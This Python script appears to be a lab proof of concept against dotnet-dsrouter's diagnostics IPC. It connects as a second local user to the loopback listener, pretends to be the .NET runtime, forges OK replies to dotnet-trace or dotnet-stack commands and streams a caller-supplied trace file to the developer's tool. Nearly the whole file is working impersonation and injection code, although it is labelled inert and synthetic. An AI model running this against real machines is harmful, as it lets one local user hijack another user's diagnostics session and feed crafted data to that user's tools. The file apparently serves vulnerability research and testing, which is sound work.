#!/usr/bin/env python3
"""Inert synthetic diagnostics-IPC attacker.

Connects to a loopback dotnet-dsrouter runtime TCP listener as a second local
uid, advertises itself as the .NET runtime, and answers the paired developer
tool's IPC commands. In "serving" mode it replies OK to the EventPipe start
command and then streams a trace file supplied by the caller; it also answers
the follow-up StopTracing command on a second connection.

No real target, credential or service is used. Trace bytes are synthetic lab
data produced by the workflow's own emitter.
"""
import os
import socket
import struct
import sys
import time

IPC_MAGIC = b"DOTNET_IPC_V1\x00"
ADVR_MAGIC = b"ADVR_V1\x00"


def recv_exact(s, n, timeout=25.0):
    s.settimeout(timeout)
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def advertise(port, cookie_byte=0x41, bad=False, timeout=10.0, wait_seconds=30.0):
    deadline = time.time() + wait_seconds
    while True:
        try:
            s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
            break
        except OSError:
            if time.time() > deadline:
                raise
            time.sleep(0.25)
    magic = b"ADVR_BAD" if bad else ADVR_MAGIC
    cookie = bytes([cookie_byte]) * 16
    pid = struct.pack("<Q", os.getpid())
    future = struct.pack("<H", 0)
    s.sendall(magic + cookie + pid + future)
    return s


def read_command(s, timeout=25.0):
    hdr = recv_exact(s, 20, timeout)
    if len(hdr) != 20:
        return None, b"", hdr
    size = struct.unpack_from("<H", hdr, 14)[0]
    cmdset = hdr[16]
    cmdid = hdr[17]
    payload = recv_exact(s, max(0, size - 20), timeout) if size > 20 else b""
    return (cmdset, cmdid, size), payload, hdr


def ok_response(session_id=None):
    if session_id is None:
        return IPC_MAGIC + struct.pack("<H", 20) + bytes([0xFF, 0x00]) + b"\x00\x00"
    return (
        IPC_MAGIC + struct.pack("<H", 28) + bytes([0xFF, 0x00]) + b"\x00\x00"
        + struct.pack("<Q", session_id)
    )


def main():
    port = int(sys.argv[1])
    mode = sys.argv[2]
    trace_path = sys.argv[3] if len(sys.argv) > 3 else None

    if mode == "bad":
        s = advertise(port, bad=True)
        s.settimeout(5)
        try:
            data = s.recv(1)
            print("BAD_ADVERT_RESULT recv_len=%d" % len(data), flush=True)
        except Exception as e:
            print("BAD_ADVERT_RESULT recv_err=%r" % (e,), flush=True)
        s.close()
        return

    if mode == "none":
        # Valid advertise only; no tool is expected to connect in this mode.
        s = advertise(port)
        print("VALID_ADVERT_ONLY", flush=True)
        time.sleep(2)
        s.close()
        return

    if mode != "serve" or not trace_path:
        print("USAGE: attacker.py <port> bad|none|serve <trace>", flush=True)
        sys.exit(2)

    with open(trace_path, "rb") as fh:
        trace = fh.read()
    print("ATTACKER mode=serve trace=%s bytes=%d" % (trace_path, len(trace)), flush=True)

    # A real runtime reconnects with the SAME runtime cookie for each tool IPC
    # connection. The dsrouter's NetServerRouterFactory keeps one endpoint and
    # waits for new streams on that cookie, so every attacker connection must
    # reuse it.
    cookie = 0x41

    # First pairing: the developer tool's EventPipe start command.
    s1 = advertise(port, cookie_byte=cookie)
    print("ADVERTISED1", flush=True)
    cmd1, payload1, hdr1 = read_command(s1)
    print("CMD1 cmd=%r payload=%d" % (cmd1, len(payload1)), flush=True)
    if cmd1 is None:
        print("NO_CMD1", flush=True)
        s1.close()
        return
    if cmd1[0] == 0x02 and cmd1[1] >= 0x02:
        s1.sendall(ok_response(0x1234567890ABCDEF) + trace)
        print("SENT_START_OK_AND_TRACE bytes=%d" % len(trace), flush=True)
    else:
        s1.sendall(ok_response())
        print("SENT_OK_NONSTART", flush=True)

    # The tool opens a new IPC connection for each later command. dotnet-trace
    # defaults --resume-runtime:true, so the next command is Process/ResumeRuntime
    # (0x04/0x01); dotnet-stack goes straight to EventPipe/StopTracing (0x02/0x01).
    s2 = advertise(port, cookie_byte=cookie)
    print("ADVERTISED2", flush=True)
    cmd2, payload2, hdr2 = read_command(s2, timeout=25.0)
    print("CMD2 cmd=%r payload=%d" % (cmd2, len(payload2)), flush=True)
    if cmd2 is not None:
        s2.sendall(ok_response())
        print("SENT_OK2", flush=True)
    if cmd2 is not None and cmd2[0] == 0x04 and cmd2[1] == 0x01:
        time.sleep(0.1)
        try:
            s2.close()
        except Exception:
            pass
        s3 = advertise(port, cookie_byte=cookie)
        print("ADVERTISED3", flush=True)
        cmd3, payload3, hdr3 = read_command(s3, timeout=25.0)
        print("CMD3 cmd=%r payload=%d" % (cmd3, len(payload3)), flush=True)
        if cmd3 is not None:
            s3.sendall(ok_response())
            print("SENT_STOP_OK", flush=True)
        time.sleep(0.5)
        try:
            s3.close()
        except Exception:
            pass
    else:
        time.sleep(0.5)
        try:
            s2.close()
        except Exception:
            pass
    try:
        s1.close()
    except Exception:
        pass
    print("ATTACKER_DONE", flush=True)


if __name__ == "__main__":
    main()
